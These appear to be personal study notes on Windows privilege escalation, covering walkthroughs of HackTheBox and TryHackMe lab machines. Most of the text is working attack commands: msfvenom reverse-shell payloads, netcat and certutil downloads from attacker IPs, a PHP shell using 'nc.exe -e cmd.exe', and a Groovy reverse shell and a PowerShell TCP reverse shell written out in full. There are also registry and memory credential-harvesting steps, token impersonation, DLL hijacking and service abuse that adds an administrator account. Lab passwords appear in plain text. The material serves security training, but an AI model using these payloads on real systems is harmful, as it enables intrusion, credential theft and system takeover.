# Windows Privilege Escalation for Beginners

[Challenge](Windows%20Privilege%20Escalation%20for%20Beginners/Challenge%2028c293acab5680dbb2f1e26a12ef94d9.md)

https://fuzzysecurity.com/tutorials/16.html

https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md

https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/

https://sushant747.gitbooks.io/total-oscp-guide/content/privilege_escalation_windows.html

https://github.com/TCM-Course-Resources/Windows-Privilege-Escalation-Resources

# Devel HTB Machine 1

Summary: Use of FTP anonymous connection to add a payload, on the system. Then execute the payload to connect via netcat and get a shell. Then with a kernell exploitation gain access as administrator. 

```bash
nmap -T3 -p- -A -v 10.10.10.5
powershell -ep bypass or load powershell #from msconsole
```

Port Scanning we found FTP port 21 and HTTP 80 open. 

We can connect and upload thing via port 21. 

We create an MSFVenom payload and then put on listening with MSFConsole, we execute and get a shell. 

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.3 LPORT=4444 -f aspx > exploit.aspx
msfconsole
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
```

## System Enumeration

Looking on system info, look at patching, drives, etc.

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"

hostname

wmic qfe #returns information from the system to see what is available and what is patch
wmic qfe get Caption,Description,HotFixID,InstalledOn

wmic logicaldisk
wmic logicaldisk get Caption,Description,providername

```

## User Enumeration

```bash
whoami
whoami /priv
whoami /groups

net user #show users on the machine
ex: net user babis #shows info on a specific user

net localgroup
net localgroup administrators
```

## **Network Enumeration**

```bash
ipconfig
ipconfig /all

arp -a #this can show another ip address

route print

netstat -ano 
#what ports are out there, how many show up when doing nmap?, maybe some sort of port forwarding with meterpreter or plank
```

## **Password Hunting**

```bash
findstr /si password *.txt
findstr /si password *.txt *.ini *.config
findstr /si password *.xml
findstr /si password *.ini

#Find all those strings in config files.
dir /s *pass* == *cred* == *vnc* == *.config*

# Find all passwords in all files.
findstr /spin "password" *.*
findstr /spin "password" *.*

#These are common files to find them in. They might be base64-encoded.
c:\sysprep.inf
c:\sysprep\sysprep.xml
c:\unattend.xml
%WINDIR%\Panther\Unattend\Unattended.xml
%WINDIR%\Panther\Unattended.xml

dir c:\*vnc.ini /s /b
dir c:\*ultravnc.ini /s /b 
dir c:\ /s /b | findstr /si *vnc.ini
```

## **Firewall and AV Enumeration**

```bash
sc query windefend #windows defender
sc queryex type=service #from this I can find third party antivirus

netsh advfirewall firewall dump
netsh firewall show state
netsh firewall show config #show ports
```

## **Exploring Automated Tools**

![image.png](Windows%20Privilege%20Escalation%20for%20Beginners/image.png)

- WinPEAS - [https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Great, requires a net.4 on the machine to work. Bat file to run also. Use the hack tricks checklist. 

- Windows PrivEsc Checklist - [https://book.hacktricks.xyz/windows/checklist-windows-privilege-escalation](https://book.hacktricks.xyz/windows/checklist-windows-privilege-escalation)
- Sherlock - [https://github.com/rasta-mouse/Sherlock](https://github.com/rasta-mouse/Sherlock)
    
    Powershell script that looks for vulnerabilities
    
- Watson - [https://github.com/rasta-mouse/Watson](https://github.com/rasta-mouse/Watson)
    
    More updated than Sherlock, we have to compile it. 
    
- PowerUp - [https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc](https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc)
    
    Great tool
    
- JAWS - [https://github.com/411Hall/JAWS](https://github.com/411Hall/JAWS)
    
    Win enum script
    
- Windows Exploit Suggester - [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)

```bash
./windows-exploit-suggester.py --update 
pip install xlrd --upgrade
python2 ./windows-exploit-suggester.py --database 2020-04-17-mssb.xls --systeminfo sysinfo.txt
```

Great tool, takes systeminfo from a txt and do checks against vulnerabilities. 

- Metasploit Local Exploit Suggester - [https://blog.rapid7.com/2015/08/11/metasploit-local-exploit-suggester-do-less-get-more/](https://blog.rapid7.com/2015/08/11/metasploit-local-exploit-suggester-do-less-get-more/)
    
    Similar to the other but ran on metasploit
    
- Seatbelt - [https://github.com/GhostPack/Seatbelt](https://github.com/GhostPack/Seatbelt)
    
    Needs compile it.
    
- SharpUp - [https://github.com/GhostPack/SharpUp](https://github.com/GhostPack/SharpUp)
    
    needs to compile it
    

## **Kernel Exploits**

Windows Kernel Exploits - [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

Kernel is a computer program that controls everything in the system. Facilitates the interaction between hardware and software. “A Translator” 

### With Metasploit

```bash
#Once you already have a session
background
use exploit/windows/local/ms10_015_kitrap0d #use one of the kernell attacks found, kitrap0d is one recomended.
set session 9 #to the session the shell was saved
set lhost tun0 #to the pc ip
set lport 5555 #different to the port we already gained access
run
```

### Manual Kernel Exploitation

```bash
msfvenom -p windows/shell_tcp LHOST=10.10.14.5 LPORT=4444 -f aspx > manual.aspx
ftp -> "loggin" -> put manual.aspx
nc -nvlp 4444
#trigger the connection ex: 10.10.10.5/manual.aspx
#Run the windows exploit suggester and look for one that can be applied to the enviroment
#for this example chimichurri exploit
#download the .exe from https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS10-059
cd Downloads -> python -m SimpleHTTPServer 80
certutil -urlcache -f http://10.10.14.5/MS10-059.exe ms.exe
ms.exe 10.10.14.5 5555
nc -nvlp 5555
#get shell
```

# Chatterbox Machine 2: **Passwords and Port Forwarding**

Summary: Find an exploit, modify it to work properly. Search a default password on the system and use it for administrator connecting to SMB via port forwarding. 

## **Gaining foothold**

```bash
nmap -T5 -p- -A 10.129.123.51
searchsploit achat
cp /usr/share/exploitdb/exploits/windows/remote/36025.py 3.py
Modify the 3.py file to work properly by changing and runing the mfvenom script and the RHost.
sudo nc -nvlp 443
python 3.py
#run the command file on gemini to updated to a python3 compatible version. 
```

Plink Download - [https://www.chiark.greenend.org.uk/~sgtatham/putty/latest.html](https://www.chiark.greenend.org.uk/~sgtatham/putty/latest.html)

## **Escalation Via Stored Passwords**

```bash
#Enumeration
systeminfo
#OS Name:                   Microsoft Windows 7 Professional 
#OS Version:                6.1.7601 Service Pack 1 Build 7601
whoami
#alfred
netuser
#alfred, administrator
netuser alfred
#Local Group Memberships      *Users
ipconfig
netstat -ano
#TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
#445 is smb and seems to be internally open, we can do later a port forward
arp -a
#look for quick wins like registry search
reg query HKLM /f password /t REG_SZ /s
#DefaultPassword    REG_SZ    Welcome1!
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
#DefaultUserName    REG_SZ    Alfred
#DefaultPassword    REG_SZ    Welcome1!
```

## **Port Forward**

```bash
#Download the latest plink.exe file, putty backend is a program that let us connect to the port asked
python -m SimpleHTTPServer 80 or  python3 -m http.server
certutil -urlcache -f http://10.10.14.107:8000/plink.exe plink.exe
apt install ssh
sudo nano /etc/ssh/sshd_config #uncomment the permitrootlogin and put it as yes
sudo service ssh start
plink.exe -l root -pw kali -R 445:10.0.0.1:445 10.10.14.107
winexe -U Administrator%Welcome1! //127.0.0.1 "cmd.exe"
```

[https://www.chiark.greenend.org.uk/~sgtatham/putty/latest.html](https://www.chiark.greenend.org.uk/~sgtatham/putty/latest.html)

#Search for the registry for passwords for quick wins. 

![image.png](Windows%20Privilege%20Escalation%20for%20Beginners/image%201.png)

# **Secnotes Machine 3: Windows Subsystem for Linux**

```bash
nmap -T5 -p- -A 10.129.122.102
```

SQL injection and Cross site  needs to be tried on every page that have some sort of input. 

With Burpsuite, and Intruder Sniper attack on the signup page, execute multiple SQL attacks, and find that the account 'OR 1 OR’  exist and loggin with it.  

![image.png](Windows%20Privilege%20Escalation%20for%20Beginners/image%202.png)

![image.png](Windows%20Privilege%20Escalation%20for%20Beginners/image%203.png)

Now we can connect via SMB. 

```bash
smbclient \\\\10.129.122.102\\new-site -U tyler
locate nc.exe
cp /share/windows-resources/binaries/nc.exe nc.exe
put nc.exe #on the smb session
```

Create a PHP reverse shell execution file with the following inside:

```bash
<?php
system('nc.exe -e cmd.exe 10.10.14.150 4444')
?>
```

Now try to connect with Netcat

```bash
put rev.php
nc -nvlp 4444
http://10.129.122.102:8808/rev.php #on the web page
```

How can we elevate privilege. Windows defender is active.

```bash
where /R c:\windows bash.exe
#c:\Windows\WinSxS\amd64_microsoft-windows-lxss-bash_31bf3856ad364e35_10.0.17134.1_none_251beae725bc7de5\bash.exe
where /R c:\windows wsl.exe
#C:\inetpub\new-site>:\Windows\WinSxS\amd64_microsoft-windows-lxss-wsl_31bf3856ad364e35_10.0.17134.1_none_686f10b5380a84cf\wsl.exe
c:\Windows\WinSxS\amd64_microsoft-windows-lxss-wsl_31bf3856ad364e35_10.0.17134.1_none_686f10b5380a84cf\wsl.exe whoami
#root
whoami
#root
hostname
#SECNOTES
uname -a
#Linux SECNOTES 4.4.0-17134-Microsoft #137-Microsoft Thu Jun 14 18:46:00 PST 2018 x86_64 x86_64 x86_64 GNU/Linux
python -c "import pty;pty.spawn('/bin/bash')" #elevate tty escape, tty escape cheat sheet
history #check for bash history on linux
#smbclient -U 'administrator%u6!4ZwgwOM#^OBf#Nwnh' \\\\127.0.0.1\\c$
```

Another way is to connect with PSexec/smbexec/wmiexec

```bash
impacket-smbexec administrator:'u6!4ZwgwOM#^OBf#Nwnh'@10.129.122.102
```

# Jeeves Machine 4 / Token Impersonation and Potato Attacks

Token are temporary keys that allow to access to a system/network without having to provide credentials. 

- Delegate : create for login into a machine or remote desktop usage.
- Impersonate: “non interactive”, attaching to a network drive or a domain logon script.

### **Impersonation Privileges**

https://github.com/gtworek/Priv2Admin

https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/windows-privilege-escalation/#eop-living-off-the-land-binaries-and-scripts

- SeAssignPrimaryToken: same as impersonation token, this is the main privilege that let us do a potato attack.

### Potato Attacks

Rotten Potato - [https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

Juicy Potato - [https://github.com/ohpe/juicy-potato](https://github.com/ohpe/juicy-potato)

## Jeeves

```bash
nmap -T5 -p- -A 10.129.6.143
#run port 80 and 50000
dirbuster #on port 50000
#found http://10.129.6.143:50000/askjeeves/
#jenkins is a very common database, it has a script console that works with Groovy
```

![image.png](Windows%20Privilege%20Escalation%20for%20Beginners/image%204.png)

Groovy Reverse Shell.

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
----------------------------------
#on host run nc on port 8044
sudo nc -nvlp 8044
whoami
whoami /priv
systeminfo -> gedit sysinfo.txt
python2 ./windows-exploit-suggester.py --database 2025-09-15-mssb.xls --systeminfo sysinfo.txt
#MS16-075 potato attack, is one of the easiest escalation attacks. 
```

## Metasploit potato attack

```bash
use exploit/multi/script/web_delivery 
show targets
set target 2
set payload windows/meterpreter/reverse_tcp
set lhost 10.10.14.150
set srvhost 10.10.14.150
run
sessions -i 1
getuid / sysinfo / getprivs
run post/multi/recon/local_exploit_suggester 

```

![image.png](Windows%20Privilege%20Escalation%20for%20Beginners/image%205.png)

```bash
#if migration from windows x86 to x64 is needed

#on the meterpreter session run:
ps
#find a process that wont crash and migrate to it
migrate 2596
#continue with the rest

#if migration from windows x86 to x64 is needed
```

```bash
use exploit/windows/local/ms16_075_reflection
use exploit/windows/local/ms16_075_reflection_juicy #if the first code didnt worked
set lport 5555
set lhost tun0
set payload windows/x64/meterpreter/reverse_tcp
set session 1
run
load incognito
list_tokens -u
impersonate_token "NT AUTHORITY\SYSTEM"
```

## Alternate Data Streams

Alternate Data Streams - [https://blog.malwarebytes.com/101/2015/07/introduction-to-alternate-data-streams/](https://blog.malwarebytes.com/101/2015/07/introduction-to-alternate-data-streams/)

PC has a primary and a secondary data stream, making possible to hide data. 

```bash
dir /R
more < hm.txt:root.txt:$DATA
```

# **Getsystem**

Build in tool from Metasploit. It tries to elevate system access on different ways. This can crash a machine so be careful. 

- Tech 1:  has the opportunity to impersonate into system.
- Tech 2: same but drops on disk. Skip running 2 as it gets caught easily by AV
- Tech 3: finds a service that runs as system and injects into it.

# Access Machine 5: RunAs

Let us run a command as somebody else, ex Admin. 

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.96.195
nmap -p21,23,80 -sCV 10.129.96.195 
ftp 10.129.96.195 #anonymous connection available
binary
get backup.mdb / get "Access Control.zip"
#Open the backup.mdb from Windows Access. Find the user table and use the security password to extract the Zip file downloaded
readpst Access\ Control.pst
#Open the created file and read the password.
telnet -l security 10.129.96.195 #use the found security user and its password
#Connect from telnet to a shell using nc.exe or a powershell reverse shell
cmdkey /list #we have admin user and credentials stored on system
C:\Windows\System32\runas.exe /user:ACCESS\Administrator /savecred "C:\Windows\System32\cmd.exe /c TYPE C:\Users\Administrator\Desktop\root.txt > C:\Users\security\root.txt"
```

Getting a Shell

```bash
#Attacker
nc -lvnp 4444
#Victim
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.150',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

--------------------------------------
Alternative
#attacker
nc -lvnp 4444
python3 -m http.server 80
#victim
certutil -urlcache -f http://10.10.14.150/nc.exe nc.exe
nc.exe 10.10.14.150 4444 -e cmd.exe
```

# TryHackMe Lab

```bash
RDP Connection
rdesktop 10.10.87.252 -g 95%
```

## **Registry**

### AutoRuns

Any task that runs automatically on the PC. 

**Detection**

Windows VM

1. Open command prompt and type: **C:\Users\User\Desktop\Tools\Autoruns\Autoruns64.exe**

2. In Autoruns, click on the ‘Logon’ tab.

3. From the listed results, notice that the “My Program” entry is pointing to “C:\Program Files\Autorun Program\program.exe”.

4. In command prompt type: **C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wvu "C:\Program Files\Autorun Program"**

5. From the output, notice that the “Everyone” user group has “FILE_ALL_ACCESS” permission on the “program.exe” file.

Run Powershell on CMD with: powershell -ep bypass

**Exploitation**

- Kali VM

1. Open command prompt and type: **msfconsole**

2. In Metasploit (msf > prompt) type: **use multi/handler**

3. In Metasploit (msf > prompt) type: **set payload windows/meterpreter/reverse_tcp**

4. In Metasploit (msf > prompt) type: **set lhost [Kali VM IP Address]**

5. In Metasploit (msf > prompt) type: **run**

6. Open an additional command prompt and type: **msfvenom -p windows/meterpreter/reverse_tcp lhost=[Kali VM IP Address] -f exe -o program.exe**

7. Copy the generated file, program.exe, to the Windows VM.

- Windows VM

1. Place program.exe in ‘**C:\Program Files\Autorun Program**’.

2. To simulate the privilege escalation effect, logoff and then log back on as an administrator user.

- Kali VM

1. Wait for a new session to open in Metasploit.

2. In Metasploit (msf > prompt) type: sessions -i [Session ID]

3. To confirm that the attack succeeded, in Metasploit (msf > prompt) type: getuid

### **AlwaysInstallElevated**

There are packages for windows called MSI Packages. This are windows installer, there are some registries features that we can have this packages automatically installed elevated. 

**Detection**

Windows VM

1.Open command prompt and type: **reg query HKLM\Software\Policies\Microsoft\Windows\Installer**

2.From the output, notice that “AlwaysInstallElevated” value is 1.

3.In command prompt type: **reg query HKCU\Software\Policies\Microsoft\Windows\Installer**

4.From the output, notice that “AlwaysInstallElevated” value is 1.

**Exploitation**

Kali VM

1. Open command prompt and type: msfconsole

2. In Metasploit (msf > prompt) type: use multi/handler

3. In Metasploit (msf > prompt) type: set payload windows/meterpreter/reverse_tcp

4. In Metasploit (msf > prompt) type: set lhost [Kali VM IP Address]

5. In Metasploit (msf > prompt) type: run

6. Open an additional command prompt and type: msfvenom -p windows/meterpreter/reverse_tcp lhost=[Kali VM IP Address] -f msi -o setup.msi

7. Copy the generated file, setup.msi, to the Windows VM.

1. ALTERNATIVE | background the metasploit normal user session and use exploit/windows/local/always_install_elevated

Windows VM

1.Place ‘setup.msi’ in ‘C:\Temp’.

2.Open command prompt and type: **msiexec /quiet /qn /i C:\Temp\setup.msi**

Enjoy your shell! :)

### **Registry: regsvc ACL**

**Detection**

Windows VM

1. Open powershell prompt and type: **Get-Acl -Path hklm:\System\CurrentControlSet\services\regsvc | fl**

![image.png](Windows%20Privilege%20Escalation%20for%20Beginners/image%206.png)

2. Notice that the output suggests that user belong to “NT AUTHORITY\INTERACTIVE” has “FullContol” permission over the registry key.

**Exploitation**

Windows VM

1. Copy ‘C:\Users\User\Desktop\Tools\Source\windows_service.c’ to the Kali VM.

```bash
python -m pyftpdlib -p 21 --write

```

Kali VM

1. Open windows_service.c in a text editor and replace the command used by the system() function to: **cmd.exe /k net localgroup administrators user /add**

2. Exit the text editor and compile the file by typing the following in the command prompt: **x86_64-w64-mingw32-gcc windows_service.c -o x.exe (NOTE: if this is not installed, use 'sudo apt install gcc-mingw-w64')** 

3. Copy the generated file x.exe, to the Windows VM.

Windows VM

1. Place x.exe in ‘C:\Temp’.

2. Open command prompt at type: **reg add HKLM\SYSTEM\CurrentControlSet\services\regsvc /v ImagePath /t REG_EXPAND_SZ /d c:\temp\x.exe /f**

3. In the command prompt type: **sc start regsvc**

4. It is possible to confirm that the user was added to the local administrators group by typing the following in the command prompt: **net localgroup administrators**

## **Executable Files**

**Detection**

Windows VM

1. Open command prompt and type: **C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wvu "C:\Program Files\File Permissions Service"**

2. Notice that the “Everyone” user group has “FILE_ALL_ACCESS” permission on the filepermservice.exe file.

---

Alternative with PowerUp

1. On a CMD run powershell -ep bypass
2. . .\Powerup.ps1
3. Invoke-AllChecks

![image.png](Windows%20Privilege%20Escalation%20for%20Beginners/image%207.png)

**Exploitation**

Windows VM

1. Open command prompt and type: **copy /y c:\Temp\x.exe "c:\Program Files\File Permissions Service\filepermservice.exe"**

2. In command prompt type: **sc start filepermsvc**

3. It is possible to confirm that the user was added to the local administrators group by typing the following in the command prompt: **net localgroup administrators**

## **Startup Applications**

**Detection**

Windows VM

1. Open command prompt and type: **icacls.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"**

2. From the output notice that the “BUILTIN\Users” group has full access ‘(F)’ to the directory.

![image.png](Windows%20Privilege%20Escalation%20for%20Beginners/image%208.png)

**Exploitation**

Kali VM

1. Open command prompt and type: **msfconsole**

2. In Metasploit (msf > prompt) type: **use multi/handler**

3. In Metasploit (msf > prompt) type: **set payload windows/meterpreter/reverse_tcp**

4. In Metasploit (msf > prompt) type: **set lhost [Kali VM IP Address]**

5. In Metasploit (msf > prompt) type: **run**

6. Open another command prompt and type: **msfvenom -p windows/meterpreter/reverse_tcp LHOST=[Kali VM IP Address] -f exe -o x.exe**

7. Copy the generated file, x.exe, to the Windows VM.

Windows VM

1. Place x.exe in “C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup”.

2. Logoff.3. Login with the administrator account credentials.

Kali VM

1. Wait for a session to be created, it may take a few seconds.

2. In Meterpreter(meterpreter > prompt) type: getuid

3. From the output, notice the user is “User-PC\Admin”

## **DLL Hijacking**

Dynamic Link Library, can be think of as an executable. Just not directly executable. Similar to linux “.so” files. On a DLL Hijacking we are looking for a specific instance. 

**Detection**

Windows VM

1. Open the Tools folder that is located on the desktop and then go the Process Monitor folder.

2. In reality, executables would be copied from the victim’s host over to the attacker’s host for analysis during run time. Alternatively, the same software can be installed on the attacker’s host for analysis, in case they can obtain it. To simulate this, right click on Procmon.exe and select ‘Run as administrator’ from the menu.

3. In procmon, select "filter".  From the left-most drop down menu, select ‘Process Name’.

4. In the input box on the same line type: **dllhijackservice.exe**

5. Make sure the line reads “Process Name is dllhijackservice.exe then Include” and click on the ‘Add’ button, then ‘Apply’ and lastly on ‘OK’.

6. Next, select from the left-most drop down menu ‘Result’.

7. In the input box on the same line type: **NAME NOT FOUND**

8. Make sure the line reads “Result is NAME NOT FOUND then Include” and click on the ‘Add’ button, then ‘Apply’ and lastly on ‘OK’.

9. Open command prompt and type: **sc start dllsvc**

10. Scroll to the bottom of the window. One of the highlighted results shows that the service tried to execute ‘C:\Temp\hijackme.dll’ yet it could not do that as the file was not found. Note that ‘C:\Temp’ is a writable location.

**Exploitation**

Windows VM

1. Copy ‘C:\Users\User\Desktop\Tools\Source\windows_dll.c’ to the Kali VM.

Kali VM

1. Open windows_dll.c in a text editor and replace the command used by the system() function to: **cmd.exe /k net localgroup administrators user /add**

2. Exit the text editor and compile the file by typing the following in the command prompt: **x86_64-w64-mingw32-gcc windows_dll.c -shared -o hijackme.dll**

3. Copy the generated file hijackme.dll, to the Windows VM.

Windows VM

1. Place hijackme.dll in ‘C:\Temp’.

2. Open command prompt and type: **sc stop dllsvc & sc start dllsvc**

3. It is possible to confirm that the user was added to the local administrators group by typing the following in the command prompt: **net localgroup administrators**

### **Service Permissions (Paths)**

### **Binary Paths**

**Detection**

Windows VM

1. Open command prompt and type: **C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wuvc daclsvc**

2. Notice that the output suggests that the user “User-PC\User” has the “SERVICE_CHANGE_CONFIG” permission.

![image.png](Windows%20Privilege%20Escalation%20for%20Beginners/image%209.png)

**Exploitation**

Windows VM

![image.png](Windows%20Privilege%20Escalation%20for%20Beginners/image%2010.png)

1. In command prompt type: **sc config daclsvc binpath= "net localgroup administrators user /add"**

2. In command prompt type: **sc start daclsvc**

3. It is possible to confirm that the user was added to the local administrators group by typing the following in the command prompt: **net localgroup administrators**

### **Unquoted Service Paths**

**Detection**

Windows VM

1. Open command prompt and type: **sc qc unquotedsvc**

2. Notice that the “BINARY_PATH_NAME” field displays a path that is not confined between quotes.

**Exploitation**

Kali VM

1. Open command prompt and type: **msfvenom -p windows/exec CMD='net localgroup administrators user /add' -f exe-service -o common.exe**

2. Copy the generated file, common.exe, to the Windows VM.

Windows VM

1. Place common.exe in ‘C:\Program Files\Unquoted Path Service’.

2. Open command prompt and type: **sc start unquotedsvc**

3. It is possible to confirm that the user was added to the local administrators group by typing the following in the command prompt: **net localgroup administrators**

## Potato Escalation -Hot Potato

**Exploitation**

Windows VM

1. In command prompt type: **powershell.exe -nop -ep bypass**

2. In Power Shell prompt type: **Import-Module C:\Users\User\Desktop\Tools\Tater\Tater.ps1**

3. In Power Shell prompt type: **Invoke-Tater -Trigger 1 -Command "net localgroup administrators user /add"**4. To confirm that the attack was successful, in Power Shell prompt type: **net localgroup administrators**

## Password Mining Escalation - Configuration Files

**Exploitation**

Windows VM

1. Open command prompt and type: **notepad C:\Windows\Panther\Unattend.xml**

2. Scroll down to the “<Password>” property and copy the base64 string that is confined between the “<Value>” tags underneath it.

Kali VM

1. In a terminal, type: **echo [copied base64] | base64 -d**2. Notice the cleartext password

## Password Mining Escalation - Memory

**Exploitation**

Kali VM

1.Open command prompt and type: **msfconsole**

2.In Metasploit (msf > prompt) type: **use auxiliary/server/capture/http_basic**

3.In Metasploit (msf > prompt) type: **set uripath x**

4.In Metasploit (msf > prompt) type: **run**

Windows VM

1.Open Internet Explorer and browse to: **http://[Kali VM IP Address]/x**

2.Open command prompt and type: **taskmgr**

3.In Windows Task Manager, right-click on the “iexplore.exe” in the “Image Name” columnand select “Create Dump File” from the popup menu.

4.Copy the generated file, iexplore.DMP, to the Kali VM.

Kali VM

1.Place ‘iexplore.DMP’ on the desktop.

2.Open command prompt and type: **strings /root/Desktop/iexplore.DMP | grep "Authorization: Basic"**

3.Select the Copy the Base64 encoded string.

4.In command prompt type: **echo -ne [Base64 String] | base64 -d**

5.Notice the credentials in the output.

## Privilege Escalation - Kernel Exploits

Establish a shell

Kali VM

1. Open command prompt and type: msfconsole

2. In Metasploit (msf > prompt) type: use multi/handler

3. In Metasploit (msf > prompt) type: set payload windows/meterpreter/reverse_tcp

4. In Metasploit (msf > prompt) type: set lhost [Kali VM IP Address]

5. In Metasploit (msf > prompt) type: run

6. Open an additional command prompt and type: msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=[Kali VM IP Address] -f exe > shell.exe

7. Copy the generated file, shell.exe, to the Windows VM.

Windows VM

1. Execute shell.exe and obtain reverse shell

**Detection & Exploitation**

Kali VM

1. In Metasploit (msf > prompt) type: **run post/multi/recon/local_exploit_suggester**

2. Identify **exploit/windows/local/ms16_014_wmi_recv_notif** as a potential privilege escalation

3. In Metasploit (msf > prompt) type: **use exploit/windows/local/ms16_014_wmi_recv_notif**

4. In Metasploit (msf > prompt) type: set SESSION [meterpreter SESSION number]

5. In Metasploit (msf > prompt) type: **set LPORT 5555**

6. In Metasploit (msf > prompt) type: run

NOTE: The shell might default to your eth0 during this attack.  If so, ensure you type set lhost [Kali VM IP Address] and run again.

## **CVE-2019-1388**

Zero Day Initiative CVE-2019-1388 - [https://www.youtube.com/watch?v=3BQKpPNlTSo](https://www.youtube.com/watch?v=3BQKpPNlTSo)

Rapid7 CVE-2019-1388 - [https://www.rapid7.com/db/vulnerabilities/msft-cve-2019-1388](https://www.rapid7.com/db/vulnerabilities/msft-cve-2019-1388)

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.39.208 
nmap -p80,3389 -sCV -Pn 10.10.39.208 
dirbuster
rdesktop 10.10.39.208 -g 95% #found -u wade, -p parzival
```

Exploit

Requires the hhupd file and internet explorer should be close. Hhupd file should not have any security feature and if so it needs to be unlocked. 

We try to run it as an Administrator, when it ask the password, we tell it to look for the certificate, this will popup a internet explorer page. 

We put on the name the following patch and click on enter: C:\windows\system32\*.*

From there we found the CMD program and open it, this will let us run as an administrator.